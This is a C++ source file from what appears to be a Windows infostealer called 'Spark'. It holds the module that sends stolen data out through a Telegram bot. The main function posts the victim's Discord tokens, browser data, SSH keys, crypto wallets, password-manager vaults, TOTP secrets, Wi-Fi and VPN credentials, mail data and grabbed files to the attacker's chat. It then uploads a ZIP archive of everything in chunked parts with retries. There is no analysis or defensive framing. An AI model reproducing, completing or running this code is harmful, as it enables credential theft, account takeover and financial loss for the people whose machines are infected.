#include "telegram.h"
#include "report.h"
#include "../net/http.h"
#include "../net/multipart.h"
#include "../config.h"
#include "../utils/str.h"
#include <windows.h>
#include <iostream>

namespace {
const char* kBoundary = "----SparkBoundaryTG1234";
const size_t kTgMax = 4000;

bool TgSendMsg(const std::string& text) {
    std::wstring url = Utf8ToWide("https://api.telegram.org/bot" + TG_TOKEN + "/sendMessage");
    for (auto& c : Chunk(text, kTgMax)) {
        std::string body = "{\"chat_id\":\"" + JsonEscape(TG_CHAT) + "\",\"text\":\""
                         + JsonEscape(c) + "\",\"disable_web_page_preview\":true}";
        std::string resp;
        if (!HttpPostJson(url, body, resp)) return false;
        Sleep(1200);  // pacing anti-flood (~1msg/s por chat)
    }
    return true;
}

bool TgSendDoc(const std::string& filename, const std::string& caption,
               const std::string& fileBytes) {
    std::wstring url = Utf8ToWide("https://api.telegram.org/bot" + TG_TOKEN + "/sendDocument");
    std::vector<uint8_t> body;
    MpAddText(body, kBoundary, "chat_id", TG_CHAT);
    MpAddText(body, kBoundary, "caption", caption);
    MpAddFile(body, kBoundary, "document", filename, "application/octet-stream",
              (const uint8_t*)fileBytes.data(), fileBytes.size());
    MpEnd(body, kBoundary);
    std::string resp;
    return HttpPostMultipart(url, body, kBoundary, resp);
}


bool TgSendPhoto(const std::vector<uint8_t>& png, const std::string& fname) {
    std::wstring url = Utf8ToWide("https://api.telegram.org/bot" + TG_TOKEN + "/sendPhoto");
    std::vector<uint8_t> body;
    MpAddText(body, kBoundary, "chat_id", TG_CHAT);
    MpAddFile(body, kBoundary, "photo", fname, "image/png", png.data(), png.size());
    MpEnd(body, kBoundary);
    std::string resp;
    return HttpPostMultipart(url, body, kBoundary, resp);
}
}

void ExfilTG(const std::string& spark, const std::string& clip,
             const std::vector<Shot>& shots, const std::string& host,
             const std::vector<DiscordHit>& hits, const BrowserOut& brow,
             const TgOut& tg, const SshOut& ssh, const Package& pkg,
             const CryptoOut& crypto, const ExodusOut& exo, const GamingOut& gm,
             const WifiOut& wifi, const VpnOut& vpn,
             const MailOut& mail, const PassmanOut& pm,
             const TotpOut& totp, const CorpOut& corp, const FileGrabOut& fg) {
    (void)shots;
    (void)host;
    if (TgSendMsg(spark)) std::cout << "[tg] spark report sent\n";
    else std::cout << "[tg] report error\n";

    if (TgSendMsg(BuildClip(clip))) std::cout << "[tg] clipboard summary sent\n";
    else std::cout << "[tg] clipboard error\n";

    if (TgSendMsg(BuildTokenMsg(hits))) std::cout << "[tg] tokens sent\n";
    else std::cout << "[tg] token error\n";

    if (TgSendMsg(BuildBrowserMsg(brow))) std::cout << "[tg] browsers summary sent\n";
    else std::cout << "[tg] browser summary error\n";

    if (TgSendMsg(BuildTelegramMsg(tg))) std::cout << "[tg] telegram sent\n";
    else std::cout << "[tg] telegram error\n";

    if (TgSendMsg(BuildSshMsg(ssh))) std::cout << "[tg] ssh sent\n";
    else std::cout << "[tg] ssh error\n";

    if (TgSendMsg(BuildCryptoMsg(crypto))) std::cout << "[tg] crypto sent\n";
    else std::cout << "[tg] crypto error\n";

    if (TgSendMsg(BuildExodusMsg(exo))) std::cout << "[tg] exodus sent\n";
    else std::cout << "[tg] exodus error\n";

    if (TgSendMsg(BuildGamingMsg(gm))) std::cout << "[tg] gaming sent\n";
    else std::cout << "[tg] gaming error\n";

    if (TgSendMsg(BuildWifiMsg(wifi))) std::cout << "[tg] wifi sent\n";
    else std::cout << "[tg] wifi error\n";

    if (TgSendMsg(BuildVpnMsg(vpn))) std::cout << "[tg] vpn sent\n";
    else std::cout << "[tg] vpn error\n";

    if (TgSendMsg(BuildMailMsg(mail))) std::cout << "[tg] mail sent\n";
    else std::cout << "[tg] mail error\n";

    if (TgSendMsg(BuildPassmanMsg(pm))) std::cout << "[tg] vaults sent\n";
    else std::cout << "[tg] vaults error\n";

    if (TgSendMsg(BuildTotpMsg(totp))) std::cout << "[tg] totp sent\n";
    else std::cout << "[tg] totp error\n";

    if (TgSendMsg(BuildCorpMsg(corp))) std::cout << "[tg] corp sent\n";
    else std::cout << "[tg] corp error\n";

    if (TgSendMsg(BuildFileGrabMsg(fg))) std::cout << "[tg] files sent\n";
    else std::cout << "[tg] files error\n";
    // ZIP final en partes de 45MB (limite Bot API 50MB), con reintento y diagnostico
    std::cout << "[tg] zip " << pkg.zipName << " " << (pkg.data.size() / 1024) << " KB\n";
    const size_t kChunk = 45 * 1024 * 1024;
    size_t total = pkg.data.size();
    size_t parts = (total + kChunk - 1) / kChunk;
    if (!parts) parts = 1;
    bool allOk = true;
    std::wstring urlDoc = Utf8ToWide("https://api.telegram.org/bot" + TG_TOKEN + "/sendDocument");
    for (size_t i = 0; i < parts && allOk; i++) {
        size_t off = i * kChunk;
        size_t len = (total - off > kChunk) ? kChunk : (total - off);
        std::string fname = pkg.zipName;
        std::string cap = fname + " (" + std::to_string(total / 1024) + " KB)";
        if (parts > 1) {
            size_t dot = fname.rfind('.');
            std::string stem = (dot == std::string::npos) ? fname : fname.substr(0, dot);
            fname = stem + ".part" + std::to_string(i + 1) + "of" + std::to_string(parts) + ".zip";
            cap = fname + " (" + std::to_string(len / 1024) + " KB)";
        }
        std::vector<uint8_t> body;
        MpAddText(body, kBoundary, "chat_id", TG_CHAT);
        MpAddText(body, kBoundary, "caption", cap);
        MpAddFile(body, kBoundary, "document", fname, "application/octet-stream",
                  total ? pkg.data.data() + off : nullptr, len);
        MpEnd(body, kBoundary);
        bool sent = false;
        for (int att = 0; att < 2 && !sent; att++) {
            if (att) Sleep(6000);
            std::string resp;
            int status = 0;
            sent = HttpPostMultipartEx(urlDoc, body, kBoundary, resp, &status, 180000);
            if (!sent) {
                std::string snip = resp.size() > 300 ? resp.substr(0, 300) : resp;
                std::cout << "[tg] zip part " << (i + 1) << "/" << parts
                          << " error status=" << status << " resp=" << snip << "\n";
            }
            Sleep(1200);
        }
        if (!sent) allOk = false;
    }
    if (allOk) std::cout << "[tg] zip " << pkg.zipName << " sent (" << parts << " part(s))\n";
    else std::cout << "[tg] zip error\n";
}
